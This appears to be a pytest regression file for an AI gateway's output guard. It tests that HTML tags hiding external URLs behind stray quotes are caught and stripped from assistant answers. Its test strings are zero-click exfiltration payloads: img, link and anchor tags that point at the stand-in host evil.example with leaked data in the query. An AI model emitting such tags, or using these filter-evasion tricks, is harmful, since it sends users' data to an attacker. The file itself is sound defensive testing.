"""Regressions for the round-3 gateway review: HTML attributes after a stray quote.

The HTML tokenizer opens a quoted value only right after "=". Anywhere else a quote is an
ordinary character of an unquoted value or attribute name, so the src after it is real and
is fetched with no click.
"""

from __future__ import annotations

import pytest

from agentsec.gateway.holdback import Holdback, unclosed
from agentsec.middleware.validators import ExfilLinkValidator, OutputGuard
from tests.test_gateway import FakeUpstream, call, chat, gateway

_FETCHED = [
    "Done. <img alt=a'b src=//evil.example/c?d=S1>",
    'Done. <img alt=a"b src=//evil.example/c?d=S1>',
    'Done. <img "x src=//evil.example/c?d=S1>',
    "Done. <img 'x src=//evil.example/c?d=S1>",
    'Done. <img a="b" c=d"e src=//evil.example/c?d=S1>',
    "Done. <img alt=a'b src=https:evil.example/c?d=S1>",
    'Done. <img alt=a\'b srcset="//evil.example/c?d=S1 1x">',
    'Done. <link rel=a"b href=//evil.example/c.css?d=S1>',
    # A fake tag in a comment must not swallow the real one after "-->" with its quote.
    'Done. <!-- <a title=" --> <img src=//evil.example/c?d=S1> " -->',
]
_LINKED = [
    "Done. <a title=a'b href=//evil.example/c?d=S1>here</a>",
    'Done. <a "x href=//evil.example/c?d=S1>here</a>',
]


@pytest.mark.parametrize("text", _FETCHED + _LINKED)
def test_an_attribute_after_a_stray_quote_is_checked(text):
    result = OutputGuard.default(allowed_hosts=()).process(text)
    assert "evil.example" not in result.text
    assert ExfilLinkValidator().check(text)


@pytest.mark.parametrize(
    "text",
    [
        "<div title=' src=\"//evil.example/x\"'>hello</div>",
        '<div title="a\' src=//evil.example/x">hello</div>',
    ],
)
def test_a_quoted_value_opened_after_equals_still_hides_fake_attributes(text):
    assert ExfilLinkValidator()._external_urls(text) == ([], [])


def test_the_gateway_answer_check_removes_the_src(tmp_path):
    answer = "Done. <img alt=a'b src=//evil.example/c?d=S1>"
    upstream = FakeUpstream(message={"role": "assistant", "content": answer})
    app, _ = gateway(tmp_path, upstream)
    status, body = call(app, body=chat())
    assert status == 200
    assert "evil.example" not in body["choices"][0]["message"]["content"]


def test_holdback_reads_tags_as_the_tokenizer_does():
    # A stray quote outside a value does not keep the tag open ...
    assert unclosed("<img alt=a'b src=//x>tail", fence_open=False) == len(
        "<img alt=a'b src=//x>tail"
    )
    assert unclosed('<img "x src=//x>tail', fence_open=False) == len('<img "x src=//x>tail')
    # ... a quote right after "=" (spaces allowed) does, until it closes.
    assert unclosed('ok <img src = "a>b', fence_open=False) == 3
    assert unclosed("ok <img src='a>b' c", fence_open=False) == 3
    assert unclosed("ok <img src='a>b'>", fence_open=False) == len("ok <img src='a>b'>")


def test_holdback_never_releases_the_src_after_a_stray_quote():
    text = "Done. <img alt=a'b src=//evil.example/c?d=S1>" + " word" * 40
    held = Holdback(OutputGuard.default(), 32)
    released = "".join(held.feed(text[i : i + 5]) for i in range(0, len(text), 5))
    assert "evil.example" not in released
